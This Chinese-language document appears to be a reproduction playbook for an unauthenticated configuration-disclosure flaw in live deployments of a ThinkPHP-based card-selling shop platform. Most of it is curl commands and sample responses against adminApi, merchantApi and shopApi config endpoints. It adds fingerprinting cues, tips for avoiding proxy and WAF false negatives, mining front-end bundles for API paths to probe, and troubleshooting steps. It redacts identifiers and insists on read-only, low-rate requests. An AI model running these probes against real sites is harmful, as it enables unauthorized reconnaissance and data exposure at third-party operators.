# 秋风发卡（16688 系现网 www 面）adminApi/merchantApi/shopApi System/config 零鉴权

## 适用面 / 指纹

- 后端为 PHP/ThinkPHP 系发卡商城，三套 app 前缀并存：`/adminApi`（管理端）、`/merchantApi`（商家端）、`/shopApi`（店铺端）；路由驼峰、大小写敏感（`adminApi`、`System/config`）。
- 响应包裹 `{"code":1,"msg":"success","time":<ts>,"data":{...}}`。注意：该产品**旧一代源站**用 `code=200`，现网面用 `code=1`——两代判据不可混用。
- 管理端/商家端前端为 Vue3 SPA（商家端入口常可直接打开 `/merchant/`，静态资源托管在云 OSS，可离线 grep 出 `merchantApi` 路径清单）。
- 现网前置常见为阿里 ESA（响应头 `Server: ESA`），主页另有 `X-Tengine-Error: denied by http_custom` 自定义规则。

## 前置条件

- 目标 HTTPS 可达；**零账号、零 Cookie、零 Token、零 Referer**。
- **必须直连**：`curl -sS -k -4 --noproxy '*'`。该域经 mitm 代理时 TLS 握手中断，走代理得到的全是假阴性。
- 请求头 `Content-Type: application/json`，body 传 `{}`。
- 串行 ≥3 秒/请求，全程只读（不调用任何 save/update 类接口）。

## 复现（三接口各自独立成立）

```bash
H='https://<target>'
U='-sS -k -4 --noproxy "*" -m 25 -H "Content-Type: application/json" -X POST -d {}'

# ① 管理端站点配置
curl $U "$H/adminApi/System/config"
#   200 / Server: ESA / application/json / ~1170B
#   {"code":1,"msg":"success","time":<ts>,"data":{
#      "website":{"title":"<SITE_TITLE>","app_name":<APP>,"copy_right":"<REDACTED>",
#                 "icp_number":"<REDACTED>","tongji":"<REDACTED>","site_status":1,"site_open":1},
#      "system":{"domain":"<target>","version":"1.0.0","debug":false},
#      "js":[]}}

# ② 商家端配置（信息量最大）
curl $U "$H/merchantApi/system/config"
#   200 / ~1933B，在 ① 的基础上多出：
#   "kefu":{"qq":<REDACTED>,"work_weixin":"https://work.weixin.qq.com/kfid/<REDACTED>",
#           "qq_group_link":"<REDACTED>"}
#   "merchant_auth":{"auth_status":1,"auth_option":4,"scene_status":1,"auth_price":0, ...}
#   "register":{"is_need_invite_code":1,"open":1,"is_need_email_verify":1}
#   "weixin_login":{"open":1}
#   "system":{"domain":"https://<target>","shop_domain":"https://<target>","version":"1.0.0"}

# ③ 店铺端口径副本
curl $U "$H/shopApi/System/config"
#   200 / ~883B，多出 "icp_license_number":"<REDACTED>"（增值电信业务经营许可证号）
```

判据：HTTP 200 且 `code=1`，`data.website` 与 `data.system.domain` 非空（字节量级 1100–2000B 区间）。

> ★ 判据分叉（最容易踩的假阴性）：现网面的配置体里**没有** `data.system.menu[]` 菜单树、也**没有** `data.safe.admin_login_path`。若照抄旧源站那代的判据「`menu[]` 非空才算命中」，会把真命中误判为未命中。

## 必做阴性对照（用来定性，别跳过）

```bash
curl $U "$H/adminApi/SystemMenu/all"
# → 200 / 66B {"code":401,"msg":"请先登录！","time":<ts>,"data":null}
```

含义：站点鉴权并未全局失效，只是 System/config 一族进了白名单。**三处 200 不等于后台已失守**；同理，负控回 401 也不能否掉前面的阳性。

## 配套匿名面

```bash
curl $U "$H/adminApi/auth/checkSafeMode"
# → 200 / 67B {"code":1,"data":{"safe_mode":0}}   # 0=未开安全模式

curl $U "$H/adminApi/Common/captchaStart"
# → 200 / ~14790B，签发 challengeId=<32位hex> + 阿里滑块背景图/拼图 base64
#   匿名即可建立验证码会话（大小写敏感：Common/captchaStart）
```

## apex / 变体 / 无关写法

```bash
# apex 只做跳转，无业务面，别当闸门
curl -sk --noproxy '*' -X POST -d {} https://<apex>/adminApi/System/config
# → 301 / 162B，Location: https://www.<domain>/adminApi/System/config

# X-Forwarded-Host 只翻转一个配置字段，不是绕过手法
curl $U -H 'X-Forwarded-Host: <any-domain>' "$H/adminApi/System/config"
# → 200 / ~1164B，仅 data.system.domain 变为 <any-domain>，website 主体仍是本域
```

## 登录面实测阴性（别重复扫）

`/admin/`、`/admin/login.html`、`/admin/index.html`、`/adminApi/user/login`、`/adminApi/User/login`、`/merchantApi/user/login`、`/merchantApi/User/login`、`/index/Api/systemConfig` 在该现网面一律 404 / 2308B（「File Not Found」基线）。

唯一例外：`GET /merchant/` → 200，是 Vue3 商家端 SPA 外壳；静态 bundle 在云 OSS 上（形如 `https://<bucket>.oss-accelerate.aliyuncs.com/assets/merchant/<build>/assets/index.<hash>.js`），可离线 grep 出完整 `merchantApi/**` 路径清单再定向探测，无需在线爆破路径。

## 首页 WAF 与存活判读

`GET /`、`/admin/` 的响应头常带 `X-Tengine-Error: denied by http_custom` 与 `acw_tc`/`cdn_sec_tc` cookie，正文是内嵌 `aliyunCaptcha` 的自定义拦截页（约 12094B、`<title>` 为空）。**首页被拦不等于站点下线**：同一 Host 的 `/adminApi`、`/merchantApi`、`/shopApi` 业务路径正常放行，判活要按业务路径判，不能只看首页状态码。

## 泄露面与影响边界

- 泄露：运营主体名称与版权、ICP 备案号、增值电信业务经营许可证号、客服 QQ / 企微 kfid / QQ 群邀请链接、商家认证开关与价格、注册邀请码与邮箱验证策略、微信登录开关、站点域名与配置版本、统计代码。
- 不含：账号、口令、密钥、token、订单数据、买家数据。
- 未登录后台、未做任何写操作 ⇒ 定级 low。若后续由此拿到后台写权限或订单数据，须另开条目。

## 失败排查

1. **三接口全 404 / 2308B**：不是同一套后台（或前缀被改）。改从管理端/商家端 SPA bundle 里 `grep -oE '(admin|merchant|shop)Api/[A-Za-z/]+'` 重新提路径清单。
2. **回 56B，或 `{"code":500,"msg":"请使用正确的后台路径访问"}`**：打到的是**旧一代源站**（有 admin_login_path 路径闸门），不是现网面；换解析面或换 Host。
3. **TLS `unexpected_eof` / 所有接口超时**：走了 mitm 代理或本机 DNS 解析异常；加 `--noproxy '*'` 并显式 `-4`。
4. **200 但正文是 HTML 拦截页**：命中首页自定义 WAF（带 `X-Tengine-Error`），业务路径可直打；若业务路径也回拦截页，则降低频率后复测，不要判为不存在。
5. **`code=0` 或 `data:null`**：多半是被前置层改写或命中了错误 vhost（多 vhost 部署必须带对 Host/SNI）。

## 操作纪律

- 只读，不碰任何 `save`/`update`/`set` 类接口。
- 串行低频；遇 429/锁定立即停手。
- 正文中的运营主体名、备案号、许可证号、客服 QQ/企微 kfid、群链接一律以 `<REDACTED>` 代替，复现无需这些真实值。